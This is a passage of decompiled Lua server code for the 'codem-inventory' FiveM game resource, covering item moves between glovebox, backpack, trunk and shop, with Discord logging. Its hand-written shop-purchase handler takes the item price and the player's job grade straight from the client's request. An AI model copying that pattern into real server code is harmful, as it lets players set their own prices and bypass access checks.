          goto lbl_189
        end
      end
      L5_2.slot = L7_2
      L6_2[L7_2] = L5_2
      A0_2.newSlot = L7_2
      goto lbl_224
      ::lbl_189::
      L8_2 = A0_2.newSlot
      L8_2 = L6_2[L8_2]
      L9_2 = A0_2.newSlot
      L9_2 = L6_2[L9_2]
      L9_2 = L9_2.amount
      L10_2 = L5_2.amount
      L9_2 = L9_2 + L10_2
      L8_2.amount = L9_2
    else
      L8_2 = FindFirstEmptySlot
      L9_2 = L6_2
      L10_2 = Config
      L10_2 = L10_2.MaxSlots
      L8_2 = L8_2(L9_2, L10_2)
      if not L8_2 then
        L9_2 = TriggerClientEvent
        L10_2 = "codem-inventory:client:notification"
        L11_2 = L1_2
        L12_2 = Locales
        L13_2 = Config
        L13_2 = L13_2.Language
        L12_2 = L12_2[L13_2]
        L12_2 = L12_2.notification
        L12_2 = L12_2.FAILEDANEWSLOT
        L9_2(L10_2, L11_2, L12_2)
        return
      end
      L9_2 = tostring
      L10_2 = L8_2
      L9_2 = L9_2(L10_2)
      L8_2 = L9_2
      L5_2.slot = L8_2
      L6_2[L8_2] = L5_2
      A0_2.newSlot = L8_2
    end
  end
  ::lbl_224::
  L8_2 = A0_2.oldSlot
  L4_2[L8_2] = nil
  L8_2 = Config
  L8_2 = L8_2.CashItem
  if L8_2 then
    L8_2 = L5_2.name
    if "cash" == L8_2 then
      L8_2 = AddMoney
      L9_2 = L1_2
      L10_2 = "cash"
      L11_2 = L5_2.amount
      L8_2(L9_2, L10_2, L11_2)
    end
  else
    L8_2 = SetInventory
    L9_2 = L1_2
    L8_2(L9_2)
  end
  L8_2 = UpdateVehicleGlovebox
  L9_2 = A0_2.plate
  L10_2 = L4_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:RemoveVehicleGloveboxItem"
  L10_2 = -1
  L11_2 = A0_2.plate
  L12_2 = A0_2.oldSlot
  L13_2 = tostring
  L14_2 = A0_2.oldSlot
  L13_2 = L13_2(L14_2)
  L13_2 = L4_2[L13_2]
  L8_2(L9_2, L10_2, L11_2, L12_2, L13_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:additem"
  L10_2 = L1_2
  L11_2 = tostring
  L12_2 = A0_2.newSlot
  L11_2 = L11_2(L12_2)
  L12_2 = tostring
  L13_2 = A0_2.newSlot
  L12_2 = L12_2(L13_2)
  L12_2 = L6_2[L12_2]
  L8_2(L9_2, L10_2, L11_2, L12_2)
  L8_2 = Config
  L8_2 = L8_2.UseDiscordWebhooks
  if L8_2 then
    L8_2 = {}
    L9_2 = GetName
    L10_2 = L1_2
    L9_2 = L9_2(L10_2)
    L10_2 = " - "
    L11_2 = L1_2
    L9_2 = L9_2 .. L10_2 .. L11_2
    L8_2.playername = L9_2
    L9_2 = L5_2.label
    L8_2.itemname = L9_2
    L9_2 = L5_2.amount
    L8_2.amount = L9_2
    L9_2 = L5_2.info
    if not L9_2 then
      L9_2 = nil
    end
    L8_2.info = L9_2
    L9_2 = "Plate : "
    L10_2 = A0_2.plate
    L11_2 = " "
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.GLOVEBOXTOINVENTORY
    L9_2 = L9_2 .. L10_2 .. L11_2 .. L12_2
    L8_2.reason = L9_2
    L9_2 = TriggerEvent
    L10_2 = "codem-inventory:CreateLog"
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ADDITEMS
    L12_2 = "green"
    L13_2 = L8_2
    L14_2 = L1_2
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2)
  end
end

L1_1(L2_1, L3_1)

RegisterServerEvent("codem-inventory:swapShopToInventory", function(shopData, playerJob)
    local source = tonumber(source)

    local identifier = Identifier[source]
    if not identifier then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
        return
    end

    local inventory = PlayerServerInventory[identifier] and PlayerServerInventory[identifier].inventory
    if not inventory then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND)
        debugprint("DÖKKAT ENVANTER BULUNAMADI 1293 SATIR")
        return
    end

    local itemData = shopData.itemname
    if not itemData then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.ITEMNOTFOUND)
        return
    end

    local shopConfig = Config.Shops[shopData.shopname]
    if not shopConfig then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.SHOPNOTFOUND)
        return
    end

    if #shopData.amount <= 0 then
        itemData.count = 1
    else
        itemData.count = shopData.amount
    end

    itemData.count = tonumber(itemData.count)
    itemData.price = tonumber(itemData.price)

    local emptySlot = FindFirstEmptySlot(inventory, Config.MaxSlots)
    if not emptySlot then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEYOUR)
        return
    end

    local masterItem = Config.Itemlist[itemData.name]
    if not masterItem then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.ITEMNOTFOUNDITEMLIST)
        return
    end

    if itemData.grade then
        if not playerJob or not playerJob.name or not playerJob.grade then
            TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.JOBNOTFOUND)
            return
        end

        local hasAccess = false
        for jobName, minGrade in pairs(shopConfig.job) do
            if playerJob.name == jobName then
                if tonumber(playerJob.grade) >= tonumber(itemData.grade) then
                    hasAccess = true
                    break
                end
            end
        end

        if not hasAccess then
            TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.NOTGRADE)
            return
        end

        if masterItem.unique then
            itemData.count = 1
        end
    else
        if masterItem.unique then
            itemData.count = 1
        end
    end

    local totalPrice = itemData.price * itemData.count
    local playerMoney = tonumber(GetPlayerMoney(source, shopData.paymentMethod))

    if playerMoney < tonumber(totalPrice) then
        TriggerClientEvent("codem-inventory:client:notification", source, Locales[Config.Language].notification.ENOUGHMONEY)
        return
    end

    if AddItem(source, masterItem.name, itemData.count) then
        RemoveMoney(source, shopData.paymentMethod, totalPrice)

        if Config.UseDiscordWebhooks then
            local logData = {
                playername = GetName(source) .. "-" .. source,
                itemname = itemData.label,
                info = shopData.info or nil,
                amount = itemData.count or itemData.amount,
                reason = Locales[Config.Language].notification.SHOPTOINVENTORY
            }

            TriggerEvent("codem-inventory:CreateLog", 
                Locales[Config.Language].notification.BUYITEM, 
                "green", 
                logData, 
                source, 
                "shop"
            )
        end
    end
end)

L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:openbackpack"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  if A0_2 then
    L3_2 = A0_2.info
    if L3_2 then
      goto lbl_33
    end
  end
  L3_2 = TriggerClientEvent
  L4_2 = "codem-inventory:client:notification"
  L5_2 = L1_2
  L6_2 = Locales
  L7_2 = Config
  L7_2 = L7_2.Language
  L6_2 = L6_2[L7_2]
  L6_2 = L6_2.notification
  L6_2 = L6_2.ITEMINFONOTFOUND
  L3_2(L4_2, L5_2, L6_2)
  do return end
  ::lbl_33::
  L3_2 = A0_2.info
  L4_2 = {}
  L5_2 = {}
  L4_2.inventory = L5_2
  L5_2 = L3_2.slot
  if not L5_2 then
    L5_2 = 0
  end
  L4_2.slot = L5_2
  L5_2 = L3_2.weight
  if not L5_2 then
    L5_2 = 0
  end
  L4_2.maxweight = L5_2
  L5_2 = L3_2.series
  L4_2.backpackname = L5_2
  L5_2 = ServerStash
  L6_2 = L3_2.series
  L5_2 = L5_2[L6_2]
  if L5_2 then
    L5_2 = ServerStash
    L6_2 = L3_2.series
    L5_2 = L5_2[L6_2]
    L5_2 = L5_2.inventory
    L4_2.inventory = L5_2
    L5_2 = L4_2.inventory
    if not L5_2 then
      L5_2 = TriggerClientEvent
      L6_2 = "codem-inventory:client:notification"
      L7_2 = L1_2
      L8_2 = Locales
      L9_2 = Config
      L9_2 = L9_2.Language
      L8_2 = L8_2[L9_2]
      L8_2 = L8_2.notification
      L8_2 = L8_2.BACKPACKINVNOTFOUND
      L5_2(L6_2, L7_2, L8_2)
      return
    end
  else
    L5_2 = ExecuteSql
    L6_2 =
    "INSERT INTO codem_new_stash (stashname, inventory) VALUES (@stashname, @inventory) ON DUPLICATE KEY UPDATE stashname = @stashname, inventory = @inventory"
    L7_2 = {}
    L8_2 = L3_2.series
    L7_2.stashname = L8_2
    L8_2 = json
    L8_2 = L8_2.encode
    L9_2 = {}
    L8_2 = L8_2(L9_2)
    L7_2.inventory = L8_2
    L5_2(L6_2, L7_2)
    L5_2 = ServerStash
    L6_2 = L3_2.series
    L7_2 = {}
    L8_2 = {}
    L7_2.inventory = L8_2
    L5_2[L6_2] = L7_2
  end
  L5_2 = TriggerClientEvent
  L6_2 = "codem-inventory:GetBackPackItem"
  L7_2 = L1_2
  L8_2 = L4_2
  L5_2(L6_2, L7_2, L8_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:SwapInventoryToBackPack"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = tostring
  L4_2 = A0_2.newSlot
  L3_2 = L3_2(L4_2)
  A0_2.newSlot = L3_2
  L3_2 = tostring
  L4_2 = A0_2.oldSlot
  L3_2 = L3_2(L4_2)
  A0_2.oldSlot = L3_2
  L3_2 = PlayerServerInventory
  L3_2 = L3_2[L2_2]
  if L3_2 then
    L3_2 = PlayerServerInventory
    L3_2 = L3_2[L2_2]
    L3_2 = L3_2.inventory
  end
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.PLAYERINVENTORYNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    return
  end
  L4_2 = A0_2.oldSlot
  L4_2 = L3_2[L4_2]
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.ITEMNOTFOUNDINGIVENSLOT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = L4_2.type
  if "bag" == L5_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.YOUCANNOTPUTABAG
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = ServerStash
  L6_2 = A0_2.backpackname
  L5_2 = L5_2[L6_2]
  if not L5_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.BACKPACKNOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = ServerStash
  L6_2 = A0_2.backpackname
  L5_2 = L5_2[L6_2]
  L5_2 = L5_2.inventory
  L6_2 = A0_2.oldSlot
  L6_2 = L3_2[L6_2]
  L6_2 = L6_2.amount
  if not L6_2 then
    L6_2 = 1
  end
  if not L5_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.BACKPACKINVNOTFOUND
    L7_2(L8_2, L9_2, L10_2)
    return
  end
  L7_2 = CheckInventoryWeight
  L8_2 = L5_2
  L9_2 = L4_2.weight
  L10_2 = L4_2.amount
  L9_2 = L9_2 * L10_2
  L10_2 = A0_2.weight
  L7_2 = L7_2(L8_2, L9_2, L10_2)
  if not L7_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.STASHFULL
    L7_2(L8_2, L9_2, L10_2)
    return
  end
  L7_2 = FindFirstEmptySlot
  L8_2 = L5_2
  L9_2 = A0_2.maxslot
  L7_2 = L7_2(L8_2, L9_2)
  if not L7_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.FAILEDANEWSLOT
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = tostring
  L9_2 = L7_2
  L8_2 = L8_2(L9_2)
  L7_2 = L8_2
  L8_2 = A0_2.newSlot
  L8_2 = L5_2[L8_2]
  if not L8_2 then
    L8_2 = A0_2.newSlot
    L5_2[L8_2] = L4_2
    L8_2 = A0_2.newSlot
    L8_2 = L5_2[L8_2]
    L9_2 = A0_2.newSlot
    L8_2.slot = L9_2
  else
    L8_2 = A0_2.newSlot
    L8_2 = L5_2[L8_2]
    L8_2 = L8_2.name
    L9_2 = L4_2.name
    if L8_2 == L9_2 then
      L8_2 = L4_2.unique
      if not L8_2 then
        L8_2 = A0_2.newSlot
        L8_2 = L5_2[L8_2]
        L8_2 = L8_2.unique
        if not L8_2 then
          goto lbl_184
        end
      end
      L4_2.slot = L7_2
      L5_2[L7_2] = L4_2
      A0_2.newSlot = L7_2
      goto lbl_201
      ::lbl_184::
      L8_2 = A0_2.newSlot
      L8_2 = L5_2[L8_2]
      L9_2 = A0_2.newSlot
      L9_2 = L5_2[L9_2]
      L9_2 = L9_2.amount
      L10_2 = L4_2.amount
      L9_2 = L9_2 + L10_2
      L8_2.amount = L9_2
    else
      L8_2 = tostring
      L9_2 = L7_2
      L8_2 = L8_2(L9_2)
      L7_2 = L8_2
      L5_2[L7_2] = L4_2
      L8_2 = L5_2[L7_2]
      L8_2.slot = L7_2
    end
  end
  ::lbl_201::
  L8_2 = A0_2.oldSlot
  L3_2[L8_2] = nil
  L8_2 = ExecuteSql
  L9_2 =
  "INSERT INTO codem_new_stash (stashname, inventory) VALUES (@stashname, @inventory) ON DUPLICATE KEY UPDATE stashname = @stashname, inventory = @inventory"
  L10_2 = {}
  L11_2 = A0_2.backpackname
  L10_2.stashname = L11_2
  L11_2 = json
  L11_2 = L11_2.encode
  L12_2 = L5_2
  L11_2 = L11_2(L12_2)
  L10_2.inventory = L11_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:removeitemtoclientInventory"
  L10_2 = L1_2
  L11_2 = A0_2.oldSlot
  L12_2 = L6_2
  L8_2(L9_2, L10_2, L11_2, L12_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:loadbackpackinventory"
  L10_2 = L1_2
  L11_2 = L5_2
  L8_2(L9_2, L10_2, L11_2)
  L8_2 = Config
  L8_2 = L8_2.CashItem
  if L8_2 then
    L8_2 = L4_2.name
    if "cash" == L8_2 then
      L8_2 = GetItemsTotalAmount
      L9_2 = L1_2
      L10_2 = "cash"
      L8_2 = L8_2(L9_2, L10_2)
      L9_2 = GetPlayer
      L10_2 = L1_2
      L9_2 = L9_2(L10_2)
      L10_2 = Config
      L10_2 = L10_2.Framework
      if "qb" ~= L10_2 then
        L10_2 = Config
        L10_2 = L10_2.Framework
        if "oldqb" ~= L10_2 then
          goto lbl_254
        end
      end
      L10_2 = L9_2.Functions
      L10_2 = L10_2.SetMoney
      L11_2 = "cash"
      L12_2 = L8_2
      L10_2(L11_2, L12_2)
      goto lbl_263
      ::lbl_254::
      L10_2 = L9_2.setMoney
      L11_2 = tonumber
      L12_2 = L8_2
      L11_2, L12_2, L13_2, L14_2, L15_2 = L11_2(L12_2)
      L10_2(L11_2, L12_2, L13_2, L14_2, L15_2)
    end
  else
    L8_2 = SetInventory
    L9_2 = L1_2
    L8_2(L9_2)
  end
  ::lbl_263::
  L8_2 = Config
  L8_2 = L8_2.UseDiscordWebhooks
  if L8_2 then
    L8_2 = {}
    L9_2 = GetName
    L10_2 = L1_2
    L9_2 = L9_2(L10_2)
    L10_2 = "-"
    L11_2 = L1_2
    L9_2 = L9_2 .. L10_2 .. L11_2
    L8_2.playername = L9_2
    L9_2 = L4_2.label
    L8_2.itemname = L9_2
    L9_2 = L4_2.amount
    L8_2.amount = L9_2
    L9_2 = L4_2.info
    if not L9_2 then
      L9_2 = nil
    end
    L8_2.info = L9_2
    L9_2 = "Canta Name :"
    L10_2 = A0_2.backpackname
    L11_2 = " "
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.INVENTORYTOBACKPACK
    L9_2 = L9_2 .. L10_2 .. L11_2 .. L12_2
    L8_2.reason = L9_2
    L9_2 = TriggerEvent
    L10_2 = "codem-inventory:CreateLog"
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ADDITEMS
    L12_2 = "green"
    L13_2 = L8_2
    L14_2 = L1_2
    L15_2 = "stash"
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2, L15_2)
  end
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:SwapBackPackToInventory"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = tostring
  L4_2 = A0_2.newSlot
  L3_2 = L3_2(L4_2)
  A0_2.newSlot = L3_2
  L3_2 = tostring
  L4_2 = A0_2.itemname
  L4_2 = L4_2.slot
  L3_2 = L3_2(L4_2)
  L4_2 = A0_2.backpackname
  L5_2 = ServerStash
  L5_2 = L5_2[L4_2]
  L5_2 = L5_2.inventory
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.BACKPACKINVNOTFOUND
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = L5_2[L3_2]
  if not L6_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.NOEMPTYSLOTAVILABLEYOUR
    L7_2(L8_2, L9_2, L10_2)
    return
  end
  L7_2 = PlayerServerInventory
  L7_2 = L7_2[L2_2]
  if L7_2 then
    L7_2 = PlayerServerInventory
    L7_2 = L7_2[L2_2]
    L7_2 = L7_2.inventory
  end
  if not L7_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.PLAYERINVENTORYNOTFOUND
    L8_2(L9_2, L10_2, L11_2)
    L8_2 = debugprint
    L9_2 = "D\196\176KKAT ENVANTER BULUNAMADI 1589 SATIR"
    L8_2(L9_2)
    return
  end
  L8_2 = CheckInventoryWeight
  L9_2 = L7_2
  L10_2 = L6_2.weight
  L11_2 = L6_2.amount
  L10_2 = L10_2 * L11_2
  L11_2 = Config
  L11_2 = L11_2.MaxWeight
  L8_2 = L8_2(L9_2, L10_2, L11_2)
  if not L8_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.INVENTORYISFULL
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = FindFirstEmptySlot
  L9_2 = L7_2
  L10_2 = Config
  L10_2 = L10_2.MaxSlots
  L8_2 = L8_2(L9_2, L10_2)
  if not L8_2 then
    L9_2 = TriggerClientEvent
    L10_2 = "codem-inventory:client:notification"
    L11_2 = L1_2
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.NOEMPTYSLOTAVILABLEYOUR
    L9_2(L10_2, L11_2, L12_2)
    return
  end
  L9_2 = tostring
  L10_2 = L8_2
  L9_2 = L9_2(L10_2)
  L8_2 = L9_2
  L9_2 = A0_2.newSlot
  L9_2 = L7_2[L9_2]
  if not L9_2 then
    L9_2 = A0_2.newSlot
    L7_2[L9_2] = L6_2
    L9_2 = A0_2.newSlot
    L9_2 = L7_2[L9_2]
    L10_2 = A0_2.newSlot
    L9_2.slot = L10_2
  else
    L9_2 = A0_2.newSlot
    L9_2 = L7_2[L9_2]
    L9_2 = L9_2.name
    L10_2 = L6_2.name
    if L9_2 == L10_2 then
      L9_2 = L6_2.unique
      if not L9_2 then
        L9_2 = A0_2.newSlot
        L9_2 = L7_2[L9_2]
        L9_2 = L9_2.unique
        if not L9_2 then
          goto lbl_152
        end
      end
      L6_2.slot = L8_2
      L7_2[L8_2] = L6_2
      A0_2.newSlot = L8_2
      goto lbl_165
      ::lbl_152::
      L9_2 = A0_2.newSlot
      L9_2 = L7_2[L9_2]
      L10_2 = A0_2.newSlot
      L10_2 = L7_2[L10_2]
      L10_2 = L10_2.amount
      L11_2 = L6_2.amount
      L10_2 = L10_2 + L11_2
      L9_2.amount = L10_2
    else
      L6_2.slot = L8_2
      L7_2[L8_2] = L6_2
      A0_2.newSlot = L8_2
    end
  end
  ::lbl_165::
  L5_2[L3_2] = nil
  L9_2 = ExecuteSql
  L10_2 =
  "INSERT INTO codem_new_stash (stashname, inventory) VALUES (@stashname, @inventory) ON DUPLICATE KEY UPDATE stashname = @stashname, inventory = @inventory"
  L11_2 = {}
  L11_2.stashname = L4_2
  L12_2 = json
  L12_2 = L12_2.encode
  L13_2 = L5_2
  L12_2 = L12_2(L13_2)
  L11_2.inventory = L12_2
  L9_2(L10_2, L11_2)
  L9_2 = TriggerClientEvent
  L10_2 = "codem-inventory:client:additem"
  L11_2 = L1_2
  L12_2 = tostring
  L13_2 = A0_2.newSlot
  L12_2 = L12_2(L13_2)
  L13_2 = tostring
  L14_2 = A0_2.newSlot
  L13_2 = L13_2(L14_2)
  L13_2 = L7_2[L13_2]
  L9_2(L10_2, L11_2, L12_2, L13_2)
  L9_2 = TriggerClientEvent
  L10_2 = "codem-inventory:client:loadbackpackinventory"
  L11_2 = L1_2
  L12_2 = L5_2
  L9_2(L10_2, L11_2, L12_2)
  L9_2 = Config
  L9_2 = L9_2.CashItem
  if L9_2 then
    L9_2 = L6_2.name
    if "cash" == L9_2 then
      L9_2 = AddMoney
      L10_2 = L1_2
      L11_2 = "cash"
      L12_2 = L6_2.amount
      L9_2(L10_2, L11_2, L12_2)
    end
  else
    L9_2 = SetInventory
    L10_2 = L1_2
    L9_2(L10_2)
  end
  L9_2 = Config
  L9_2 = L9_2.UseDiscordWebhooks
  if L9_2 then
    L9_2 = {}
    L10_2 = GetName
    L11_2 = L1_2
    L10_2 = L10_2(L11_2)
    L11_2 = "-"
    L12_2 = L1_2
    L10_2 = L10_2 .. L11_2 .. L12_2
    L9_2.playername = L10_2
    L10_2 = L6_2.label
    L9_2.itemname = L10_2
    L10_2 = L6_2.amount
    L9_2.amount = L10_2
    L10_2 = L6_2.info
    if not L10_2 then
      L10_2 = nil
    end
    L9_2.info = L10_2
    L10_2 = "Canta Name :"
    L11_2 = A0_2.backpackname
    L12_2 = " "
    L13_2 = Locales
    L14_2 = Config
    L14_2 = L14_2.Language
    L13_2 = L13_2[L14_2]
    L13_2 = L13_2.notification
    L13_2 = L13_2.BACKPACKTOINVENTORY
    L10_2 = L10_2 .. L11_2 .. L12_2 .. L13_2
    L9_2.reason = L10_2
    L10_2 = TriggerEvent
    L11_2 = "codem-inventory:CreateLog"
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.ADDITEMS
    L13_2 = "green"
    L14_2 = L9_2
    L15_2 = L1_2
    L16_2 = "stash"
    L10_2(L11_2, L12_2, L13_2, L14_2, L15_2, L16_2)
  end
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:splitItemTrunk"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2
  L1_2 = tonumber
  L2_2 = source
  L1_2 = L1_2(L2_2)
  L2_2 = cooldown
  L2_2 = L2_2[L1_2]
  if L2_2 then
    return
  else
    L2_2 = cooldown
    L2_2[L1_2] = true
    L2_2 = SetTimeout
    L3_2 = 400
    function L4_2()
      local L0_3, L1_3
      L0_3 = cooldown
      L1_3 = L1_2
      L0_3[L1_3] = nil
    end

    L2_2(L3_2, L4_2)
  end
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = VehicleInventory
  L4_2 = A0_2.plate
  L3_2 = L3_2[L4_2]
  if L3_2 then
    L3_2 = VehicleInventory
    L4_2 = A0_2.plate
    L3_2 = L3_2[L4_2]
    L3_2 = L3_2.trunk
  end
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.VEHICLEPLATENOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    return
  end
  L4_2 = tostring
  L5_2 = A0_2.item
  L5_2 = L5_2.slot
  L4_2 = L4_2(L5_2)
  L4_2 = L3_2[L4_2]
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.ITEMNOTFOUNDINGIVENSLOT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = tonumber
  L6_2 = L4_2.amount
  L5_2 = L5_2(L6_2)
  if L5_2 <= 1 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.CANNOTSPLIT
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = FindFirstEmptySlot
  L6_2 = L3_2
  L7_2 = A0_2.maxslot
  L5_2 = L5_2(L6_2, L7_2)
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
